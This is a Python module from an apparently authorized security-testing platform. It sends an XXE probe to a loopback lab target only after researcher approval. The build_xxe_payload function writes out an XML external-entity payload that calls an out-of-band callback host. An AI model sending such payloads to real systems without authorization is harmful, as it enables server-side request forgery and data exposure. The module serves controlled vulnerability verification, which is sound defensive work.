"""Approval-bound OAST-assisted XXE request-body workflow.

XXE cannot be tested by the read-only GET class sweep: the entity declaration
must be sent in a request body and the request is state-changing, so it requires
an explicit researcher approval bound to the exact operation fingerprint
(including the body SHA-256). This service makes that workflow concrete without
enabling autonomous XML probing:

1. ``prepare`` issues one per-attempt OAST token, builds a fixed inert XML
   document declaring an external entity pointing at the controlled callback,
   and calls ``execute_live_request`` with POST and no approval. Nothing is sent;
   the policy gateway records a pending approval bound to the exact body digest.
2. The researcher reviews and approves that approval through the normal
   approval path.
3. ``execute`` reuses the exact prepared body, dispatches once with the approval
   (the transport consumes it at the effect boundary), waits for a bounded
   callback on the token, and asks the deterministic ``SRF-02`` verifier to decide
   from encrypted Evidence plus the token-correlated ``OAST_CALLBACK`` Evidence.

The callback URL is never accepted from the caller: it is the explicit OAST
service's issued token URL. The workflow is loopback-lab only in this release.
"""
from __future__ import annotations

import hashlib
import json
import re
import uuid
from urllib.parse import urlsplit

from research_core.class_verifiers import verify as verify_class
from research_core.domain import EngagementState
from research_core.execution import evidence_projection
from research_core.live_request import execute_live_request
from research_core.origin_policy import is_loopback_origin
from research_core.store import EvidenceStore, Store


class XxeProbeRefused(ValueError):
    """The OAST-backed XXE body probe was refused before dispatch."""


def build_xxe_payload(callback_url: str) -> bytes:
    """Build the fixed XML external-entity payload for one OAST callback URL."""
    text = str(callback_url or "").strip()
    parsed = urlsplit(text)
    if (
        parsed.scheme not in {"http", "https"}
        or not parsed.netloc
        or any(ch in text for ch in "\"'<>\r\n ")
        or len(text) > 1_024
    ):
        raise XxeProbeRefused("the OAST callback URL is not safe for the XML entity")
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE root [<!ENTITY xxe SYSTEM "{text}">]>\n'
        "<root><data>&xxe;</data></root>"
    ).encode("utf-8")


class XxeOastBodyService:
    def __init__(
        self,
        store: Store,
        evidence_store: EvidenceStore,
        oast_service: object,
        *,
        oast_callback_timeout: float = 5.0,
    ):
        if not callable(getattr(oast_service, "issue_token", None)):
            raise TypeError("XxeOastBodyService requires an OAST service")
        if not callable(getattr(oast_service, "token_for_id", None)):
            raise TypeError("XxeOastBodyService requires OAST token lookup")
        if not callable(getattr(oast_service, "wait_for_callback", None)):
            raise TypeError("XxeOastBodyService requires callback waiting")
        self.store = store
        self.evidence_store = evidence_store
        self.oast_service = oast_service
        timeout = float(oast_callback_timeout)
        if not 0.1 <= timeout <= 60.0:
            raise ValueError("oast_callback_timeout must be between 0.1 and 60 seconds")
        self.oast_callback_timeout = timeout
        self._prepared: dict[str, dict[str, object]] = {}

    def prepare(
        self,
        engagement_id: str,
        *,
        url: str,
        rollback_plan: str,
        purpose: str = "XXE OAST body conformance probe",
        content_type: str = "application/xml",
    ) -> dict[str, object]:
        engagement = self.store.get_engagement(str(engagement_id))
        if engagement is None or engagement.state is not EngagementState.ACTIVE:
            raise XxeProbeRefused("an ACTIVE Engagement is required")
        if not engagement.policy_approved:
            raise XxeProbeRefused("an approved Engagement policy is required")
        if self.store.is_global_kill_switch_active():
            raise XxeProbeRefused("the global kill switch is active")
        destination = str(url or "").strip()
        if not is_loopback_origin(destination):
            raise XxeProbeRefused(
                "the XXE OAST body workflow is loopback-lab only in this release"
            )
        if not str(rollback_plan or "").strip():
            raise XxeProbeRefused("a recovery plan is required for the XML POST")
        base_url = str(getattr(self.oast_service, "base_url", "") or "").strip()
        if not base_url:
            raise XxeProbeRefused(
                "an explicit OAST callback base URL and receiver are required"
            )
        token = self.oast_service.issue_token(
            str(engagement_id),
            label="xxe-body-probe",
            ttl_seconds=max(600, int(self.oast_callback_timeout * 2) + 60),
        )
        token_id = str(token.get("token_id") or "")
        callback_url = str(token.get("callback_url") or "")
        if not token_id or not callback_url.startswith(("http://", "https://")):
            raise XxeProbeRefused("the OAST service did not issue a callback URL")
        body = build_xxe_payload(callback_url)
        headers = (("Content-Type", str(content_type or "application/xml")),)
        pending = execute_live_request(
            store=self.store,
            evidence_store=self.evidence_store,
            engagement_id=str(engagement_id),
            method="POST",
            url=destination,
            purpose=str(purpose),
            headers=headers,
            body=body,
            rollback_plan=str(rollback_plan),
            local_lab=True,
        )
        if pending.get("status") != "AWAITING_APPROVAL" or not pending.get("approval_id"):
            raise XxeProbeRefused(
                "the XXE body probe did not produce a pending approval: "
                f"{pending.get('status')} {pending.get('message')}"
            )
        prepared_id = str(uuid.uuid4())
        self._prepared[prepared_id] = {
            "engagement_id": str(engagement_id),
            "url": destination,
            "purpose": str(purpose),
            "rollback_plan": str(rollback_plan),
            "content_type": str(content_type or "application/xml"),
            "token_id": token_id,
            "body_sha256": hashlib.sha256(body).hexdigest(),
            "body_bytes": len(body),
            "approval_id": str(pending["approval_id"]),
        }
        return {
            "status": "AWAITING_APPROVAL",
            "prepared_id": prepared_id,
            "approval_id": str(pending["approval_id"]),
            "operation_id": pending.get("operation_id"),
            "token_id": token_id,
            "callback_url": callback_url,
            "payload_sha256": hashlib.sha256(body).hexdigest(),
            "payload_bytes": len(body),
            "network_request_sent": False,
        }

    def execute(
        self,
        engagement_id: str,
        *,
        prepared_id: str,
        approval_id: str,
    ) -> dict[str, object]:
        state = self._prepared.get(str(prepared_id))
        if state is None:
            raise XxeProbeRefused("no prepared XXE body probe with that id")
        if str(state.get("engagement_id")) != str(engagement_id):
            raise XxeProbeRefused("the prepared probe belongs to another Engagement")
        if not str(approval_id or "").strip():
            raise XxeProbeRefused("an explicit researcher approval_id is required")
        if self.store.is_global_kill_switch_active():
            raise XxeProbeRefused("the global kill switch is active")
        token_row = self.oast_service.token_for_id(str(state["token_id"]))
        if token_row is None or str(token_row.get("engagement_id")) != str(engagement_id):
            raise XxeProbeRefused("the prepared OAST token is no longer valid")
        callback_url = (
            str(getattr(self.oast_service, "base_url", "") or "").rstrip("/")
            + str(token_row.get("callback_path") or "")
        )
        body = build_xxe_payload(callback_url)
        if hashlib.sha256(body).hexdigest() != str(state["body_sha256"]):
            raise XxeProbeRefused("the prepared XML body digest no longer matches")
        headers = (("Content-Type", str(state["content_type"])),)
        with evidence_projection("SRF-02"):
            result = execute_live_request(
                store=self.store,
                evidence_store=self.evidence_store,
                engagement_id=str(engagement_id),
                method="POST",
                url=str(state["url"]),
                purpose=str(state["purpose"]),
                headers=headers,
                body=body,
                rollback_plan=str(state["rollback_plan"]),
                approval_id=str(approval_id),
                local_lab=True,
            )
        if result.get("status") != "COMPLETED" or not result.get("evidence_id"):
            return {
                "status": result.get("status") or "REFUSED",
                "message": result.get("message") or "the approved XML POST did not complete",
                "evidence_ids": [],
                "network_request_sent": bool(result.get("network_request_sent")),
            }
        self._prepared.pop(str(prepared_id), None)
        execution_evidence_id = str(result["evidence_id"])
        evidence_ids = [execution_evidence_id]
        callback = self.oast_service.wait_for_callback(
            str(state["token_id"]),
            timeout_seconds=self.oast_callback_timeout,
        )
        callback_valid = False
        callback_evidence_id = ""
        callback_id = ""
        if isinstance(callback, dict):
            callback_id = str(callback.get("callback_id") or "")
            callback_evidence_id = str(callback.get("evidence_id") or "")
            token_ok = str(callback.get("token_id") or "") == str(state["token_id"])
            engagement_ok = str(callback.get("engagement_id") or "") == str(engagement_id)
            evidence_ok = False
            if callback_evidence_id:
                record = self.store.get_evidence(callback_evidence_id)
                evidence_ok = bool(
                    record is not None
                    and str(record.get("engagement_id")) == str(engagement_id)
                    and str(record.get("evidence_type")) == "OAST_CALLBACK"
                )
                if evidence_ok:
                    evidence_ids.append(callback_evidence_id)
            callback_valid = bool(callback_id and token_ok and engagement_ok and evidence_ok)
        try:
            payload = json.loads(
                self.evidence_store.read_verified(
                    execution_evidence_id,
                    accessor="xxe-body-verifier",
                    purpose="XXE request-body verification",
                )
            )
        except Exception:
            payload = None
        mapping: dict[str, object] = {"mapped": []}
        if isinstance(payload, dict):
            mapping["mapped"] = [{"_payload": payload}]
        if callback_valid:
            mapping["oast_callbacks"] = [
                {
                    "valid": True,
                    "callback_id": callback_id,
                    "token_id": str(state["token_id"]),
                }
            ]
        verdict = verify_class(
            "SRF-02",
            {"dimensions": {"subclass_id": "SRF-02"}},
            mapping,
        )
        if verdict is None:
            verdict_dict: dict[str, object] = {
                "subclass": "SRF-02",
                "verdict": "INCONCLUSIVE",
                "confirms": False,
                "reason": "the SRF-02 verifier is not registered",
            }
        else:
            verdict_dict = verdict.to_dict()
        self.store.record_event(
            str(engagement_id),
            "XXE_OAST_BODY_PROBE_EXECUTED",
            {
                "subclass_id": "SRF-02",
                "verdict": verdict_dict.get("verdict"),
                "evidence_ids": evidence_ids,
                "callback_correlated": callback_valid,
            },
        )
        return {
            "status": "COMPLETED",
            "verdict": verdict_dict,
            "evidence_ids": evidence_ids,
            "callback_id": callback_id if callback_valid else "",
            "payload_sha256": str(state["body_sha256"]),
            "network_request_sent": True,
        }


__all__ = ["XxeOastBodyService", "XxeProbeRefused", "build_xxe_payload"]
